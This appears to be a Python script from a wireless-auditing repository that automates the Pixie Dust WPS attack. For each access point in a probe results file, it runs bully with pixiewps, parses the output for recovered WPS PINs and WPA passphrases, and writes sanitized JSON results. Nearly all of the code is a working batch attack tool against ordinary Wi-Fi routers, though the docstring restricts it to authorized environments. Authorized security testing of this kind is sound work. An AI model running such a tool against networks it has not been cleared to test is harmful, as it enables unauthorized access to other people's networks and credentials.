#!/usr/bin/env python3
"""Pixie Dust (M1-M3) check on APs with captured M1, for authorized environments.

Runs `bully -d` (bully + pixiewps small-DH exchange) on a dedicated monitor
interface for each M1-successful target from m1_probe_results.json, stops on
PIN found / AP rejection / timeout, and stores sanitized results (WPA PSK never
written to disk). This is an active WPS exchange: use only on authorized APs.
"""
from __future__ import annotations

import argparse
import json
import os
import pty
import re
import select
import signal
import subprocess
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[1]
DEFAULT_INPUT = REPO_ROOT / "data" / "cache" / "m1_probe_results.json"
DEFAULT_OUT = REPO_ROOT / "data" / "cache" / "pixie_results.json"
ANSI_RE = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")
PIN_RE = re.compile(r"PIN FOUND:\s*['\"]?([0-9]{8})")
MAC_RE = re.compile(r"^[0-9A-F]{2}(?::[0-9A-F]{2}){5}$")


def clean_text(raw: str) -> str:
    return ANSI_RE.sub("", raw).replace("\r", "")


def mask_sensitive(text: str) -> str:
    text = re.sub(r"(WPA PSK\s*:\s*)'[^']*'", r"\1'***'", text)
    text = re.sub(r"(WPA PSK\s*:\s*)\S+", r"\1***", text)
    return text


def reset_interface(iface: str, channel: int) -> None:
    subprocess.run(
        ["sudo", "-n", "airmon-ng", "stop", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False,
    )
    time.sleep(0.6)
    subprocess.run(
        ["sudo", "-n", "airmon-ng", "start", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False,
    )
    time.sleep(0.6)
    subprocess.run(
        ["sudo", "-n", "iw", "dev", iface, "set", "channel", str(channel)],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False,
    )
    time.sleep(0.2)


def run_bully(
    iface: str,
    bssid: str,
    channel: int,
    is_5ghz: bool,
    timeout: float,
) -> tuple[str, float, int | None]:
    if not MAC_RE.fullmatch(bssid):
        raise ValueError(f"BSSID inválido: {bssid!r}")
    token = bssid.replace(":", "").lower()
    subprocess.run(
        ["sudo", "-n", "rm", "-f", f"/root/.bully/{token}.run", f"/root/.bully/{token}.pins"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False,
    )
    cmd = [
        "sudo", "-n", "bully", "-b", bssid, "-c", str(channel),
        "-d", "-A", "-v", "4",
    ]
    if is_5ghz:
        cmd.append("-5")
    cmd.append(iface)
    master, slave = pty.openpty()
    start = time.time()
    proc = subprocess.Popen(
        cmd, stdout=slave, stderr=slave, stdin=slave, close_fds=True,
        start_new_session=True,
    )
    os.close(slave)
    buf = b""
    first_wpsfail: float | None = None
    deadline = start + timeout
    try:
        while time.time() < deadline:
            ready, _, _ = select.select([master], [], [], 0.25)
            if ready:
                try:
                    chunk = os.read(master, 4096)
                except OSError:
                    break
                if not chunk:
                    break
                buf += chunk
                text = clean_text(buf.decode("utf-8", "replace"))
                if PIN_RE.search(text) or "Pixie-Dust] WPS pin not found" in text:
                    time.sleep(0.3)
                    break
                if "WPSFail" in text or "M2D or out of sequence" in text:
                    if first_wpsfail is None:
                        first_wpsfail = time.time()
                    elif time.time() - first_wpsfail >= 2.0:
                        break
                if "Unable to get a beacon" in text:
                    break
            if proc.poll() is not None:
                break
    finally:
        if proc.poll() is None:
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGINT)
            except ProcessLookupError:
                pass
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                try:
                    os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
                except ProcessLookupError:
                    pass
                try:
                    proc.wait(timeout=2)
                except subprocess.TimeoutExpired:
                    pass
        try:
            os.close(master)
        except OSError:
            pass
    elapsed = time.time() - start
    code = proc.poll()
    return clean_text(buf.decode("utf-8", "replace")), elapsed, code


def classify(text: str) -> dict[str, Any]:
    pin_match = PIN_RE.search(text)
    result: dict[str, Any] = {
        "success": bool(pin_match),
        "pin_found": pin_match.group(1) if pin_match else None,
        "wpa_psk_recovered": "WPA PSK" in text,
        "m3_received": "E-Hash1" in text or "hash1" in text.lower(),
        "m2_rejected": "WPSFail" in text or "M2D or out of sequence" in text,
        "pixiewps_ran": "Running pixiewps" in text or "Pixie-Dust" in text,
        "beacon_error": "Unable to get a beacon" in text,
        "status": "timeout",
    }
    if result["success"]:
        result["status"] = "pin_found"
    elif result["beacon_error"]:
        result["status"] = "no_beacon"
    elif "WPS pin not found" in text:
        result["status"] = "pixie_not_vulnerable"
    elif result["m2_rejected"]:
        result["status"] = "ap_rejects_m2"
    elif result["m3_received"]:
        result["status"] = "m3_received_no_pin"
    return result


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Pixie Dust M1-M3 (entorno autorizado)")
    parser.add_argument("--input", default=str(DEFAULT_INPUT))
    parser.add_argument("--out", default=str(DEFAULT_OUT))
    parser.add_argument("--iface", default="wlan1")
    parser.add_argument("--timeout", type=float, default=25.0)
    parser.add_argument("--only", nargs="*", default=None)
    args = parser.parse_args(argv)

    data = json.loads(Path(args.input).read_text(encoding="utf-8"))
    targets = [t for t in data.get("targets", []) if t.get("probe", {}).get("success")]
    if args.only:
        wanted = {b.upper() for b in args.only}
        targets = [t for t in targets if t["bssid"].upper() in wanted]
    print(f"APs con M1 recibida a probar con Pixie: {len(targets)}", flush=True)
    results: list[dict[str, Any]] = []
    for number, target in enumerate(targets, 1):
        bssid = target["bssid"]
        channel = target.get("channel")
        freq = target.get("freq_mhz") or 0
        print(f"[{number}/{len(targets)}] {bssid} {target.get('ssid')} ch={channel} "
              f"freq={freq} sig={target.get('signal_dbm')}", flush=True)
        if not bssid or not channel or not MAC_RE.fullmatch(bssid):
            record = {"bssid": bssid, "ssid": target.get("ssid"), "status": "invalid_target"}
            results.append(record)
            print("  -> objetivo inválido", flush=True)
            continue
        reset_interface(args.iface, int(channel))
        text, elapsed, code = run_bully(
            args.iface, bssid, int(channel), int(freq) >= 5000, args.timeout,
        )
        info = classify(text)
        lines = [line.strip() for line in text.splitlines() if line.strip()]
        record = {
            "bssid": bssid,
            "ssid": target.get("ssid"),
            "channel": channel,
            "freq_mhz": freq,
            "signal_dbm": target.get("signal_dbm"),
            "manufacturer": (target.get("m1") or {}).get("manufacturer"),
            "model_name": (target.get("m1") or {}).get("model_name"),
            "elapsed": round(elapsed, 2),
            "exit_code": code,
            **info,
            "output_tail": [mask_sensitive(line) for line in lines[-25:]],
        }
        results.append(record)
        print(f"  -> {info['status']} ({elapsed:.1f}s) "
              f"pin_found={info['pin_found']} m3={info['m3_received']} "
              f"m2_rejected={info['m2_rejected']}", flush=True)
    out = {
        "schema_version": 1,
        "generated_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "iface": args.iface,
        "results": results,
    }
    out_path = Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(out, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    print(f"\nresultados en {out_path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
